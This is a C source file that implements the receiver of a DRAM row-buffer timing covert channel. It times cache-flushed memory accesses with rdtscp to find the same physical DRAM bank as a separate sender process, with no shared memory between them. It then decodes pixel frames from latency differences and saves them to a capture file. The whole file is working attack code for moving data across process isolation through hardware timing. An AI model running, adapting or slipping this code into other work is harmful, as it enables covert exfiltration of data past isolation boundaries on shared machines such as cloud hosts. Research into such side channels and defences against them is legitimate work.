#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/mman.h>
#include <sched.h>
#include <x86intrin.h>

static inline uint64_t rdtscp_ordered(void) {
    unsigned int aux;
    uint64_t t = __rdtscp(&aux);
    _mm_lfence();
    return t;
}

static inline uint64_t get_ns(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC_RAW, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static double calibrate_tsc_ghz(void) {
    uint64_t ns0 = get_ns(), c0 = rdtscp_ordered();
    struct timespec req = {0, 100000000};
    nanosleep(&req, NULL);
    uint64_t c1 = rdtscp_ordered(), ns1 = get_ns();
    return (double)(c1 - c0) / (double)(ns1 - ns0);
}

static int cmp_u64(const void *a, const void *b) {
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}

static int cmp_u16(const void *a, const void *b) {
    uint16_t x = *(const uint16_t *)a, y = *(const uint16_t *)b;
    return (x > y) - (x < y);
}

static int cmp_dbl(const void *a, const void *b) {
    double x = *(const double *)a, y = *(const double *)b;
    return (x > y) - (x < y);
}

static inline uint64_t probe_once(volatile uint64_t *p, uint64_t *sink) {
    _mm_clflush((const void *)p);
    _mm_mfence();
    uint64_t t0 = rdtscp_ordered();
    *sink ^= *p;
    asm volatile("" : "+r"(*sink) :: "memory");
    _mm_lfence();
    uint64_t t1 = rdtscp_ordered();
    return t1 - t0;
}

static double measure_pair_ns(volatile uint64_t *a, volatile uint64_t *b, double ghz) {
    uint64_t s[64];
    uint64_t sink = 0;
    for (int i = 0; i < 64; i++) {
        _mm_clflush((const void *)a);
        _mm_clflush((const void *)b);
        _mm_mfence();
        uint64_t t0 = rdtscp_ordered();
        uint64_t va = *a, vb = *b;
        sink ^= (va + vb);
        asm volatile("" : "+r"(sink) :: "memory");
        _mm_lfence();
        s[i] = rdtscp_ordered() - t0;
    }
    qsort(s, 64, sizeof(uint64_t), cmp_u64);
    if (sink == 0xdeadbeefULL) fprintf(stderr, ".");
    return s[32] / ghz;
}

static double measure_l1_hit_ns(volatile uint64_t *p, double ghz) {
    uint64_t s[1000];
    uint64_t sink = *p;
    for (int i = 0; i < 1000; i++) {
        uint64_t t0 = rdtscp_ordered();
        sink ^= *p;
        asm volatile("" : "+r"(sink) :: "memory");
        _mm_lfence();
        s[i] = rdtscp_ordered() - t0;
    }
    qsort(s, 1000, sizeof(uint64_t), cmp_u64);
    if (sink == 0xdeadbeefULL) fprintf(stderr, ".");
    return s[500] / ghz;
}

static double measure_l3_hit_ns(uint8_t *buf, double ghz) {
    // Thrash L1 (32KB) + L2 (256KB) by walking 2MB array (fits inside 6MB L3), then measure a line in it
    size_t span = 2ULL * 1024 * 1024;
    uint64_t s[512];
    uint64_t sink = 0;
    volatile uint64_t *target = (volatile uint64_t *)(buf + 1024);
    for (int i = 0; i < 512; i++) {
        sink ^= *target; // bring into L1/L2/L3
        // evict from L1+L2 (256KB) while staying within 6MB L3
        for (size_t off = 4096; off < span; off += 4096) {
            sink ^= *(volatile uint64_t *)(buf + off);
        }
        _mm_lfence();
        uint64_t t0 = rdtscp_ordered();
        sink ^= *target;
        asm volatile("" : "+r"(sink) :: "memory");
        _mm_lfence();
        s[i] = rdtscp_ordered() - t0;
    }
    qsort(s, 512, sizeof(uint64_t), cmp_u64);
    if (sink == 0xdeadbeefULL) fprintf(stderr, ".");
    return s[256] / ghz;
}

typedef struct {
    char magic[4];        // "DRMA"
    uint32_t width;
    uint32_t height;
    uint32_t start_frame;
    uint32_t num_frames;
    uint32_t bit_us;
    uint32_t frame_gap_us;
    double tsc_ghz;
} cap_hdr_t;

int main(int argc, char **argv) {
    int cpu = 4;
    const char *out_cap = NULL;
    const char *out_cal = NULL;
    uint32_t width = 120, height = 90, start_frame = 0, num_frames = 30;
    uint64_t data_start_ns = 0;
    uint64_t bit_us = 14;
    uint64_t frame_gap_us = 2000;
    uint64_t cal_half_ms = 50;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--cpu") == 0 && i + 1 < argc) cpu = atoi(argv[++i]);
        else if (strcmp(argv[i], "--out-cap") == 0 && i + 1 < argc) out_cap = argv[++i];
        else if (strcmp(argv[i], "--out-cal") == 0 && i + 1 < argc) out_cal = argv[++i];
        else if (strcmp(argv[i], "--width") == 0 && i + 1 < argc) width = (uint32_t)atoi(argv[++i]);
        else if (strcmp(argv[i], "--height") == 0 && i + 1 < argc) height = (uint32_t)atoi(argv[++i]);
        else if (strcmp(argv[i], "--start-frame") == 0 && i + 1 < argc) start_frame = (uint32_t)atoi(argv[++i]);
        else if (strcmp(argv[i], "--num-frames") == 0 && i + 1 < argc) num_frames = (uint32_t)atoi(argv[++i]);
        else if (strcmp(argv[i], "--start-ns") == 0 && i + 1 < argc) data_start_ns = strtoull(argv[++i], NULL, 10);
        else if (strcmp(argv[i], "--bit-us") == 0 && i + 1 < argc) bit_us = strtoull(argv[++i], NULL, 10);
        else if (strcmp(argv[i], "--frame-gap-us") == 0 && i + 1 < argc) frame_gap_us = strtoull(argv[++i], NULL, 10);
        else if (strcmp(argv[i], "--cal-half-ms") == 0 && i + 1 < argc) cal_half_ms = strtoull(argv[++i], NULL, 10);
    }
    if (!out_cap || data_start_ns == 0) {
        fprintf(stderr, "Usage: %s --out-cap <cap.bin> [--out-cal <cal.json>] --start-ns <mono_raw_ns> --width 120 --height 90 --num-frames N [--bit-us 14]\n", argv[0]);
        return 1;
    }

    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);

    double ghz = calibrate_tsc_ghz();
    fprintf(stderr, "[Receiver pid=%d cpu=%d] TSC=%.6f GHz\n", getpid(), cpu, ghz);

    // Allocate Receiver's OWN private anonymous memory (zero sharing with Sender)
    size_t sz = 256ULL * 1024 * 1024;
    uint8_t *buf = mmap(NULL, sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (buf == MAP_FAILED) { perror("mmap"); return 1; }
    madvise(buf, sz, MADV_HUGEPAGE);
    for (size_t off = 0; off < sz; off += 4096) buf[off] = (uint8_t)(off >> 12);

    double l1_ns = measure_l1_hit_ns((volatile uint64_t *)(buf + 4096), ghz);
    double l3_ns = measure_l3_hit_ns(buf + (8ULL << 20), ghz);
    fprintf(stderr, "[Receiver] Cache baselines (rdtscp+lfence): L1=%.1f ns, L3=%.1f ns\n", l1_ns, l3_ns);

    // Phase 0 + Phase 1A: Self-discover physical DRAM banks & lock onto the true SAME-BANK conflict (delta >= +30 ns)
    // Repeat with fresh random candidate batches if the first batch missed Sender's exact physical bank (1/48).
    volatile uint64_t *banks[96];
    int n_banks = 0;
    double med_on[96], med_off[96], med_d[96];
    int best_b = -1, ctrl_b = -1;
    double best_med_d = -1e9;
    uint64_t half_ns = cal_half_ms * 1000000ULL;
    uint64_t tmp[64], sink = 0;

    // First discover distinct bank representatives (use strict 138 ns double-check to avoid false dedup)
    srand(99);
    for (int trial = 0; trial < 3000 && n_banks < 56; trial++) {
        size_t off = ((size_t)(rand() % 60000) * 4096ULL);
        volatile uint64_t *cand = (volatile uint64_t *)(buf + off);
        int dup = 0;
        for (int b = 0; b < n_banks; b++) {
            double p1 = measure_pair_ns(banks[b], cand, ghz);
            if (p1 > 138.0) {
                double p2 = measure_pair_ns(banks[b], cand, ghz);
                if (p2 > 138.0) { dup = 1; break; }
            }
        }
        if (!dup) banks[n_banks++] = cand;
    }
    fprintf(stderr, "[Receiver] Self-discovered %d distinct physical DRAM bank candidates.\n", n_banks);

    int N_ROUNDS = 7;
    double r_on[96][7], r_off[96][7], r_delta[96][7];
    for (int attempt = 0; attempt < 4; attempt++) {
        if (attempt > 0) {
            // Add 40 fresh random pages and scan those!
            fprintf(stderr, "[Receiver] Attempt %d: best delta was %.1f ns (<30 ns), scanning 48 fresh pages...\n",
                    attempt, best_med_d);
            n_banks = 48;
            for (int b = 0; b < n_banks; b++) {
                size_t off = ((size_t)(rand() % 60000) * 4096ULL);
                banks[b] = (volatile uint64_t *)(buf + off);
            }
        }
        for (int r = 0; r < N_ROUNDS; r++) {
            uint64_t s = get_ns() / half_ns;
            while (1) {
                uint64_t ns = get_ns(), cur = ns / half_ns;
                if (cur > s && (cur & 1ULL) == 0 && (ns - cur * half_ns) > 3000000ULL) { s = cur; break; }
                _mm_pause();
            }
            for (int b = 0; b < n_banks; b++) {
                volatile uint64_t *other = banks[(b + 1) % n_banks];
                for (int k = 0; k < 32; k++) {
                    probe_once(other, &sink);
                    tmp[k] = probe_once(banks[b], &sink);
                }
                qsort(tmp, 32, sizeof(uint64_t), cmp_u64);
                r_on[b][r] = tmp[16] / ghz;
            }
            while (1) {
                uint64_t ns = get_ns(), cur = ns / half_ns;
                if (cur > s && (cur & 1ULL) == 1 && (ns - cur * half_ns) > 3000000ULL) { s = cur; break; }
                _mm_pause();
            }
            for (int b = 0; b < n_banks; b++) {
                volatile uint64_t *other = banks[(b + 1) % n_banks];
                for (int k = 0; k < 32; k++) {
                    probe_once(other, &sink);
                    tmp[k] = probe_once(banks[b], &sink);
                }
                qsort(tmp, 32, sizeof(uint64_t), cmp_u64);
                r_off[b][r] = tmp[16] / ghz;
                r_delta[b][r] = r_on[b][r] - r_off[b][r];
            }
        }
        best_b = -1; best_med_d = -1e9;
        for (int b = 0; b < n_banks; b++) {
            qsort(r_on[b], N_ROUNDS, sizeof(double), cmp_dbl);
            qsort(r_off[b], N_ROUNDS, sizeof(double), cmp_dbl);
            qsort(r_delta[b], N_ROUNDS, sizeof(double), cmp_dbl);
            med_on[b] = r_on[b][N_ROUNDS / 2];
            med_off[b] = r_off[b][N_ROUNDS / 2];
            med_d[b] = r_delta[b][N_ROUNDS / 2];
            if (med_d[b] > best_med_d) { best_med_d = med_d[b]; best_b = b; }
        }
        if (best_med_d >= 30.0) break;
    }

    double min_abs = 1e9;
    for (int b = 0; b < n_banks; b++) {
        if (b == best_b) continue;
        // Ensure ctrl_b is genuinely on a different physical bank (pair latency < 115 ns)
        if (med_d[b] * med_d[b] < min_abs) {
            if (measure_pair_ns(banks[best_b], banks[b], ghz) < 120.0) {
                min_abs = med_d[b] * med_d[b];
                ctrl_b = b;
            }
        }
    }
    if (best_b < 0 || ctrl_b < 0) {
        fprintf(stderr, "[Receiver] bank lock failed!\n");
        return 1;
    }
    fprintf(stderr, "[Receiver] LOCKED target=bank[%d] (OFF=%.1f ns, ON=%.1f ns, delta=%+.1f ns), ctrl=bank[%d] (delta=%+.1f ns)\n",
            best_b, med_off[best_b], med_on[best_b], best_med_d, ctrl_b, med_d[ctrl_b]);

    // Phase 1B: Collect high-resolution 1ns bimodal histogram (20,000 samples each) BEFORE data_start_ns - 300ms
    #define HIST_BINS 400
    uint32_t h_hit[HIST_BINS] = {0}, h_conf[HIST_BINS] = {0};
    uint32_t hc_hit[HIST_BINS] = {0}, hc_conf[HIST_BINS] = {0};
    uint32_t n_hit = 0, n_conf = 0;
    uint64_t cal_stop_ns = data_start_ns - 350000000ULL;

    for (int r = 0; r < 20 && get_ns() < cal_stop_ns; r++) {
        uint64_t s = get_ns() / half_ns;
        while (get_ns() < cal_stop_ns) {
            uint64_t ns = get_ns(), cur = ns / half_ns;
            if (cur > s && (cur & 1ULL) == 0 && (ns - cur * half_ns) > 3000000ULL) { s = cur; break; }
            _mm_pause();
        }
        if (get_ns() >= cal_stop_ns) break;
        for (int k = 0; k < 1000 && get_ns() < cal_stop_ns; k++) {
            uint64_t cc = probe_once(banks[ctrl_b], &sink);
            uint64_t cb = probe_once(banks[best_b], &sink);
            int bc = (int)(cc / ghz); if (bc < 0) bc = 0; if (bc >= HIST_BINS) bc = HIST_BINS - 1;
            int bb = (int)(cb / ghz); if (bb < 0) bb = 0; if (bb >= HIST_BINS) bb = HIST_BINS - 1;
            hc_conf[bc]++; h_conf[bb]++; n_conf++;
        }
        while (get_ns() < cal_stop_ns) {
            uint64_t ns = get_ns(), cur = ns / half_ns;
            if (cur > s && (cur & 1ULL) == 1 && (ns - cur * half_ns) > 3000000ULL) { s = cur; break; }
            _mm_pause();
        }
        if (get_ns() >= cal_stop_ns) break;
        for (int k = 0; k < 1000 && get_ns() < cal_stop_ns; k++) {
            uint64_t cc = probe_once(banks[ctrl_b], &sink);
            uint64_t cb = probe_once(banks[best_b], &sink);
            int bc = (int)(cc / ghz); if (bc < 0) bc = 0; if (bc >= HIST_BINS) bc = HIST_BINS - 1;
            int bb = (int)(cb / ghz); if (bb < 0) bb = 0; if (bb >= HIST_BINS) bb = HIST_BINS - 1;
            hc_hit[bc]++; h_hit[bb]++; n_hit++;
        }
    }
    fprintf(stderr, "[Receiver] Calibration histogram collected: %u Row-Hit samples, %u Row-Conflict samples.\n", n_hit, n_conf);
    fflush(stderr);

    // Save calibration JSON immediately
    if (out_cal) {
        FILE *cf = fopen(out_cal, "w");
        if (cf) {
            fprintf(cf, "{\n");
            fprintf(cf, "  \"tsc_ghz\": %.6f,\n", ghz);
            fprintf(cf, "  \"l1_hit_ns\": %.2f,\n", l1_ns);
            fprintf(cf, "  \"l3_hit_ns\": %.2f,\n", l3_ns);
            fprintf(cf, "  \"n_banks\": %d,\n", n_banks);
            fprintf(cf, "  \"target_bank_idx\": %d,\n", best_b);
            fprintf(cf, "  \"ctrl_bank_idx\": %d,\n", ctrl_b);
            fprintf(cf, "  \"n_hit_samples\": %u,\n", n_hit);
            fprintf(cf, "  \"n_conf_samples\": %u,\n", n_conf);
            fprintf(cf, "  \"banks_off_ns\": [");
            for (int b = 0; b < n_banks; b++) fprintf(cf, "%.2f%s", med_off[b], b + 1 < n_banks ? "," : "");
            fprintf(cf, "],\n  \"banks_on_ns\": [");
            for (int b = 0; b < n_banks; b++) fprintf(cf, "%.2f%s", med_on[b], b + 1 < n_banks ? "," : "");
            fprintf(cf, "],\n  \"hist_hit_1ns\": [");
            for (int i = 0; i < HIST_BINS; i++) fprintf(cf, "%u%s", h_hit[i], i + 1 < HIST_BINS ? "," : "");
            fprintf(cf, "],\n  \"hist_conf_1ns\": [");
            for (int i = 0; i < HIST_BINS; i++) fprintf(cf, "%u%s", h_conf[i], i + 1 < HIST_BINS ? "," : "");
            fprintf(cf, "],\n  \"hist_ctrl_hit_1ns\": [");
            for (int i = 0; i < HIST_BINS; i++) fprintf(cf, "%u%s", hc_hit[i], i + 1 < HIST_BINS ? "," : "");
            fprintf(cf, "],\n  \"hist_ctrl_conf_1ns\": [");
            for (int i = 0; i < HIST_BINS; i++) fprintf(cf, "%u%s", hc_conf[i], i + 1 < HIST_BINS ? "," : "");
            fprintf(cf, "]\n}\n");
            fclose(cf);
        }
    }

    // Prepare capture output file
    FILE *of = fopen(out_cap, "wb");
    if (!of) { perror("fopen out_cap"); return 1; }
    cap_hdr_t chdr;
    memcpy(chdr.magic, "DRMA", 4);
    chdr.width = width;
    chdr.height = height;
    chdr.start_frame = start_frame;
    chdr.num_frames = num_frames;
    chdr.bit_us = (uint32_t)bit_us;
    chdr.frame_gap_us = (uint32_t)frame_gap_us;
    chdr.tsc_ghz = ghz;
    fwrite(&chdr, sizeof(chdr), 1, of);

    uint32_t n_pix = width * height;
    uint16_t *frame_out = malloc(sizeof(uint16_t) * n_pix * 2); // interleaved [target_ns10, ctrl_ns10]
    if (!frame_out) { fprintf(stderr, "oom\n"); return 1; }

    volatile uint64_t *r_tgt = banks[best_b];
    volatile uint64_t *r_ctl = banks[ctrl_b];

    uint64_t bit_ns = bit_us * 1000ULL;
    uint64_t guard_ns = (bit_ns >= 8000ULL) ? 1500ULL : (bit_ns / 6);
    uint64_t frame_ns = (uint64_t)n_pix * bit_ns + frame_gap_us * 1000ULL;
    double scale_ns10 = 10.0 / ghz;

    // Wait for exact data_start_ns
    uint64_t now0 = get_ns();
    if (now0 > data_start_ns) {
        fprintf(stderr, "[Receiver] WARNING: calibration overran data_start_ns by %.1f ms!\n", (now0 - data_start_ns) / 1e6);
    }
    while (get_ns() < data_start_ns) _mm_pause();

    uint16_t s_tgt[256], s_ctl[256];
    uint64_t missed_pixels = 0;

    for (uint32_t f = 0; f < num_frames; f++) {
        uint64_t f_start = data_start_ns + (uint64_t)f * frame_ns;
        for (uint32_t p = 0; p < n_pix; p++) {
            uint64_t t_win_start = f_start + (uint64_t)p * bit_ns + guard_ns;
            uint64_t t_win_end   = f_start + (uint64_t)(p + 1) * bit_ns - guard_ns;

            while (get_ns() < t_win_start) _mm_pause();

            int cnt = 0;
            while (get_ns() < t_win_end && cnt < 256) {
                uint64_t cc = probe_once(r_ctl, &sink);
                uint64_t ct = probe_once(r_tgt, &sink);
                uint32_t vc = (uint32_t)(cc * scale_ns10 + 0.5);
                uint32_t vt = (uint32_t)(ct * scale_ns10 + 0.5);
                s_ctl[cnt] = (vc > 65535) ? 65535 : (uint16_t)vc;
                s_tgt[cnt] = (vt > 65535) ? 65535 : (uint16_t)vt;
                cnt++;
            }

            if (cnt > 0) {
                qsort(s_tgt, cnt, sizeof(uint16_t), cmp_u16);
                qsort(s_ctl, cnt, sizeof(uint16_t), cmp_u16);
                frame_out[2 * p + 0] = s_tgt[cnt / 2];
                frame_out[2 * p + 1] = s_ctl[cnt / 2];
            } else {
                frame_out[2 * p + 0] = 0;
                frame_out[2 * p + 1] = 0;
                missed_pixels++;
            }
        }
        fwrite(frame_out, sizeof(uint16_t), n_pix * 2, of);
        if ((f + 1) % 100 == 0 || f + 1 == num_frames) {
            fflush(of);
            fprintf(stderr, "[Receiver] captured %u / %u frames (missed_pix=%lu)\n", f + 1, num_frames, missed_pixels);
            fflush(stderr);
        }
    }

    fclose(of);
    free(frame_out);
    if (sink == 0xdeadbeefULL) fprintf(stderr, ".");
    fprintf(stderr, "[Receiver] complete. total missed_pixels=%lu\n", missed_pixels);
    return 0;
}
